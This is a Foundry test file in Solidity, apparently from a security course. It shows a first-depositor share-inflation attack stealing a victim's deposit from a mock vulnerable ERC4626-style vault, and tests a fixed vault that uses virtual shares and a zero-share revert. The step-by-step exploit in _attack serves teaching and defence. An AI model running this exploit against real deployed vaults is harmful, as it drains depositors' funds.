// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {VulnerableVault} from "../../src/04-vault-inflation/VulnerableVault.sol";
import {FixedVault} from "../../src/04-vault-inflation/FixedVault.sol";

interface IVault {
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function redeem(uint256 shares, address receiver) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

contract VaultInflationTest is Test {
    MockERC20 internal token;
    address internal attacker = makeAddr("attacker");
    address internal victim = makeAddr("victim");

    uint256 internal constant VICTIM_DEPOSIT = 10_000 ether;

    function setUp() public {
        token = new MockERC20("Token", "TKN", 18);
        token.mint(attacker, VICTIM_DEPOSIT + 1);
        token.mint(victim, VICTIM_DEPOSIT);
    }

    /// @dev The attack, step by step. The attacker sees the victim's deposit in the mempool
    ///      and front-runs it on an EMPTY vault.
    function _attack(IVault vault) internal {
        // 1. Become the first depositor with 1 wei -> 1 share (vulnerable vault).
        vm.startPrank(attacker);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1, attacker);
        // 2. "Donate" assets directly: totalAssets jumps, totalSupply stays at 1.
        //    Share price is now ~10,000 ether per share.
        token.transfer(address(vault), VICTIM_DEPOSIT);
        vm.stopPrank();

        // 3. Victim's deposit converts to 10_000e18 * 1 / (10_000e18 + 1) = 0 shares.
        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(VICTIM_DEPOSIT, victim);
        vm.stopPrank();
    }

    function test_exploit_firstDepositorInflation_stealsDeposit() public {
        IVault vault = IVault(address(new VulnerableVault(token)));
        _attack(vault);

        assertEq(vault.balanceOf(victim), 0, "victim minted zero shares");

        // 4. Attacker redeems its single share for the entire vault.
        vm.prank(attacker);
        vault.redeem(1, attacker);

        assertEq(token.balanceOf(attacker), 2 * VICTIM_DEPOSIT + 1, "attacker doubled its money");
        assertEq(token.balanceOf(victim), 0, "victim lost everything");
    }

    function test_fix_virtualShares_attackUnprofitable() public {
        IVault vault = IVault(address(new FixedVault(token)));
        _attack(vault);

        uint256 victimShares = vault.balanceOf(victim);
        assertGt(victimShares, 0, "victim receives shares");

        uint256 attackerShares = vault.balanceOf(attacker);
        vm.prank(attacker);
        vault.redeem(attackerShares, attacker);
        vm.prank(victim);
        vault.redeem(victimShares, victim);

        // Attacker spent 10,000e18 + 1 and gets back roughly half: the donation is shared
        // with the 1e6 virtual shares. Victim loses less than 0.0001%.
        assertLt(token.balanceOf(attacker), (VICTIM_DEPOSIT * 51) / 100, "attacker lost ~half");
        assertGt(token.balanceOf(victim), (VICTIM_DEPOSIT * 999_999) / 1_000_000, "victim ~whole");
    }

    function test_fix_zeroShareDepositReverts() public {
        FixedVault vault = new FixedVault(token);
        // Even with a huge donation, a deposit that would round to 0 shares reverts.
        token.mint(address(vault), 1e30);
        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        vm.expectRevert(FixedVault.ZeroShares.selector);
        vault.deposit(1, victim);
        vm.stopPrank();
    }

    /// @dev Fuzz: deposit-then-redeem can never return more than was put in (rounding favours vault).
    function testFuzz_fix_noFreeValueFromRoundTrip(uint256 seed, uint256 donation, uint256 amount) public {
        FixedVault vault = new FixedVault(token);
        seed = bound(seed, 1, 1e30);
        donation = bound(donation, 0, 1e30);
        amount = bound(amount, 1, 1e30);

        token.mint(address(this), seed + amount);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(seed, address(this));
        token.mint(address(vault), donation);

        address user = makeAddr("user");
        token.mint(user, amount);
        vm.startPrank(user);
        token.approve(address(vault), type(uint256).max);
        if (vault.convertToShares(amount) == 0) return; // would revert ZeroShares - nothing to test
        uint256 shares = vault.deposit(amount, user);
        if (vault.convertToAssets(shares) == 0) return;
        uint256 out = vault.redeem(shares, user);
        vm.stopPrank();

        assertLe(out, amount, "round trip must not create value");
    }
}
